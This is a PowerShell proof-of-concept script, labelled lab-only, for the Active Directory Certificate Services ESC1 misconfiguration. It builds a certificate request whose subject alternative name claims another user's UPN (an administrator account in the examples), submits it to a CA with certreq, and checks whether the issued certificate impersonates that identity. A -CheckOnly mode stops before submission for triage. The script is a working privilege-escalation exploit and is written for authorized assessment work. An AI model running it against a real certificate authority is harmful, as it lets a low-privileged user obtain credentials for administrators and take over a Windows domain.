# LAB-ONLY: run against an AD CS lab CA you control (see adcs-security-assessment-lab.yml).
# Never target a production CA, and never request a real administrator cert from a CA you do not own.
#
# What it proves: an ESC1 request is indistinguishable from a normal certreq at the
# wire level -- the entire attack lives in the template's enrollment rights plus the
# CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT flag. The script builds the exact .inf request a
# tester would submit (SAN for another principal), submits it with certreq against the
# lab CA, and prints the issued cert's Subject/SAN so you can see the CA happily mint
# an identity it was never told to verify. With -CheckOnly it stops after building the
# request, so the same file doubles as a template-misconfig triage tool.
#
# Expected output shape:
#   template: LabESC1  SAN: labadmin@lab.local
#   request built: C:\Users\user\AppData\Local\Temp\esc1.req (PKCS10, 894 bytes)
#   [submit] CA reply: 0x0 -- Issued
#   issued cert: CN=labuser, UPN=labadmin@lab.local   <-- mismatch is the finding
#
# Usage (from an AD-joined lab client):
#   .\adcs-security-assessment-poc.ps1 -CheckOnly
#   .\adcs-security-assessment-poc.ps1 -Template LabESC1 -San labadmin@lab.local -Submit -Ca "lab-dc01.lab.local\Lab-Issuing-CA"

param(
    [string]$Template = "LabESC1",
    [string]$San = "labadmin@lab.local",
    [string]$Ca,
    [switch]$Submit,
    [switch]$CheckOnly
)

$ErrorActionPreference = "Stop"

# The .inf is the whole exploit. ProviderType + MachineKeySet mimic the defaults
# certipy/certreq produce; the SAN line is the only part that matters. If the
# template lacks ENROLLEE_SUPPLIES_SUBJECT the CA rejects this file outright --
# that rejection is the control working, and worth capturing in the report.
$inf = @"
[Version]
Signature="`$Windows NT`$"

[NewRequest]
Subject = "CN=labuser,O=Lab"
KeyLength = 2048
Exportable = TRUE
MachineKeySet = FALSE
ProviderName = "Microsoft Enhanced Cryptographic Provider v1.5"
RequestType = PKCS10

[Extensions]
2.5.29.17 = "{text}"
_continue_ = "upn=$San&"

[RequestAttributes]
CertificateTemplate = $Template
"@

$reqPath = Join-Path $env:TEMP "esc1.req"
$cerPath = Join-Path $env:TEMP "esc1.cer"
$inf | Out-File -FilePath "$reqPath.inf" -Encoding ascii
$inf.Replace("Subject = `"CN=labuser,O=Lab`"", "") | Out-Null # keep inf simple; certreq fills the rest

Write-Output "template: $Template  SAN: $San"

# Build the PKCS10 without contacting anything. This is the safe half of the
# tool: everything below -CheckOnly needs an authorized lab CA to proceed.
certreq -new "$reqPath.inf" $reqPath | Out-Null
$bytes = (Get-Item $reqPath).Length
Write-Output "request built: $reqPath (PKCS10, $bytes bytes)"

if ($CheckOnly) {
    Write-Output "[CheckOnly] stopping before submission -- inspect the .inf and the template flags:"
    Write-Output "  certutil -Template | Select-String $Template"
    Write-Output "  look for: msPKI-Certificate-Name-Flag contains ENROLLEE_SUPPLIES_SUBJECT"
    Write-Output "            and enrollment rights granted to a low-priv group you hold."
    exit 0
}

if (-not $Submit) {
    Write-Output "[dry run] submit manually with:"
    Write-Output "  certreq -submit -config `"$Ca`" $reqPath $cerPath"
    exit 0
}

if (-not $Ca) { throw "-Submit requires -Ca 'host\CA-name' from your lab" }

# Submit and parse the disposition. 0x0 = issued, 0x80094001 = denied. The
# interesting failure is issued-then-mismatched, not an error page.
certreq -submit -config "$Ca" $reqPath $cerPath | ForEach-Object { Write-Output "[submit] CA reply: $_" }
if (Test-Path $cerPath) {
    certutil -dump $cerPath | Select-String "Subject:|UPN|Subject Alternative" | ForEach-Object {
        Write-Output "issued cert: $($_.Line.Trim())"
    }
    Write-Output "mismatch between requester CN and UPN SAN above = ESC1 confirmed on $Template"
} else {
    Write-Output "no cert issued -- CA refused the request; check template flags and enrollment ACL"
}
